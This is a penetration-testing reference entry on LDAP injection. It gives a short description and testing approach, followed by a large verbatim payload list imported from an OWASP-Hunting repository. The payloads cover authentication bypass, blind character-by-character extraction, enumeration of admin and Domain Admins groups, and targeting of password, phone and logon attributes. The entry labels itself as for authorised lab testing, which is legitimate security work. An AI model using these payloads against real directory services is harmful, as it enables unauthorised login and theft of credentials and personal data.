<!-- status: done -->
## WEB-HUNT-08 · LDAP Injection {#web-hunt-08}

> **Source — OWASP-Hunting v1.0.2** · repo category `LDAP-Injection` · group *Injection*. Imported verbatim: description, attack vectors, testing approach and **all payload files** (payloads unmodified). [OWASP-Hunting]
>
> **SRB topic:** [WEB-INJ-03 · LDAP Injection](#web-inj-03)

> ⚠ **Lab / authorised use only — payloads here can modify data, execute code, or disrupt service.** Use non-destructive proofs; never run in production.

### In plain English [SRB]
Input is concatenated into an LDAP filter, so `*)(uid=*` style payloads change the filter logic to bypass auth or dump directory entries.

### Description
LDAP Injection is an attack used to exploit web applications that construct LDAP statements based on user input. When an application fails to properly sanitize user input, it's possible to modify LDAP statements through techniques similar to SQL injection.

### Common Attack Vectors
- Login forms
- Search fields
- User directory lookups
- Authentication systems

### Testing Approach
Submit LDAP metacharacters and operators in input fields to test if the application is vulnerable to LDAP injection.

### Payload files — imported verbatim [OWASP-Hunting]

<details class="payloads"><summary><code>ldap-injection-payloads.txt</code> — 182 lines [OWASP-Hunting]</summary>

~~~~text
# LDAP Injection Payloads

# Basic LDAP injection
*
*(uid=*)
*(cn=*)
*(objectClass=*)

# Authentication bypass
*)(uid=*))(|(uid=*
*)(|(uid=*))
*)(cn=admin)(|(cn=*
admin)(&(uid=*))

# Filter bypass
*)(objectClass=*))(&(objectClass=*
*)(|(password=*))
*)(cn=*)(|(cn=*

# Blind LDAP injection
*)(cn=a*
*)(cn=ad*
*)(cn=adm*
*)(cn=admin*

# Boolean-based
(&(uid=admin)(password=*))
(&(uid=admin)(!(password=wrong)))
(|(uid=admin)(uid=administrator))

# Wildcard usage
uid=*
cn=*
sn=*
mail=*

# Attribute extraction
*)(objectClass=*))(%26(objectClass=*
*)(uid=*))(%26(uid=*

# Extended filter injection
*)(|(objectClass=*))
*))%00
%28%29
%26
%7C
*()|%26'
*()|&'
*(|(mail=*))
*(|(objectclass=*))

# Advanced authentication bypass
*)(&(objectClass=*))
*))%00(cn=administrator
admin*)((|userpassword=*)
admin*)((|mail=*))
*)((|(cn=*))
*)(uid=*))(&(uid=*))

# Privilege escalation attempts
*)(userAccountControl:1.2.840.113556.1.4.803:=512)
*)(adminCount=1)
*)(memberOf=CN=Domain Admins*)
*)(memberOf=*)

# Time-based blind LDAP injection
*)(cn=admin))(|(cn=*
*)(cn=a*)(|(cn=*
*)(cn=ab*)(|(cn=*
*)(cn=abc*)(|(cn=*

# Special characters and encoding
%2a
%28
%29
%26
%7c
*%00
%00*
*%20
%20*

# DN injection
cn=*,ou=*,dc=*
cn=admin,ou=*,dc=*
cn=*,ou=users,dc=*

# Multi-attribute injection
(&(uid=admin)(userPassword=*))
(&(cn=admin)(mail=*))
(&(objectClass=person)(uid=*))
(|(&(uid=admin)(userPassword=*))(uid=backup))

# Error-based injection
()
(&)
(|)
(!)
(&(uid=admin)(!(cn=*)))

# Filter chain attacks
*))(|(objectClass=*
*))(|(mail=*
*))(|(userPassword=*

# Attribute enumeration
(uid=*)
(cn=*)
(sn=*)
(mail=*)
(telephoneNumber=*)
(userPassword=*)
(description=*)

# Nested filter injection
(&(uid=admin)(&(cn=*)))
(|(&(uid=admin)(cn=*))(uid=test))
(&(objectClass=person)(|(uid=admin)(uid=root)))

# Comment injection
*);#
*);-- 
*)//

# Group enumeration
(memberOf=cn=admins*)
(memberOf=cn=users*)
(memberOf=*)

# Substring search
(cn=adm*)
(cn=*admin)
(cn=*admin*)
(uid=a*)
(mail=*@admin.com)

# Range queries
(uidNumber>=1000)
(uidNumber<=5000)
(createTimestamp>=20200101000000Z)

# Matching rule and OID-based filters
(userAccountControl:1.2.840.113556.1.4.803:=2)
(userAccountControl:1.2.840.113556.1.4.803:=512)
(userAccountControl:1.2.840.113556.1.4.804:=2)
(primaryGroupID:1.2.840.113556.1.4.803:=512)
(adminCount:1.2.840.113556.1.4.803:=1)

# Recursive group membership (AD-specific)
(memberOf:1.2.840.113556.1.4.1941:=CN=Domain Admins,CN=Users,DC=example,DC=com)
(memberOf:1.2.840.113556.1.4.1941:=CN=Administrators,CN=Builtin,DC=example,DC=com)
(memberOf:1.2.840.113556.1.4.1941:=CN=Remote Desktop Users,CN=Builtin,DC=example,DC=com)

# Presence and negation chaining
(&(!(uid=guest))(uid=*))
(&(!(userPassword=*))(uid=*))
(|(!(mail=*))(mail=*@corp.local))
(&(!(accountExpires=0))(accountExpires=*))

# Escaping and encoded character probes
(\2a)
(\28)
(\29)
(\5c)
(\00)
\2a\28\29\5c\00

# Extensible match probes
(cn:caseExactMatch:=Administrator)
(uid:caseIgnoreMatch:=admin)
(mail:caseIgnoreIA5Match:=admin@example.com)
(displayName:caseIgnoreSubstringsMatch:=adm*)

# Nested boolean branch expansions
(&(|(uid=admin)(uid=administrator))(!(accountStatus=disabled)))
(|(&(cn=admin)(!(lockedOut=TRUE)))(&(uid=root)(objectClass=person)))
(&(|(memberOf=cn=admins*)(memberOf=cn=ops*))(!(pwdAccountLockedTime=*)))

# Data exfiltration-oriented attribute targeting
(|(description=*)(info=*)(comment=*))
(&(objectClass=person)(|(telephoneNumber=*)(mobile=*)(homePhone=*)))
(&(objectClass=user)(|(lastLogon=*)(pwdLastSet=*)(badPwdCount=*)))
~~~~

</details>

### Sources
OWASP-Hunting v1.0.2 — repo category `LDAP-Injection` (README + ldap-injection-payloads.txt), MIT-licensed. Cross-ref: WEB-INJ-03 · LDAP Injection.
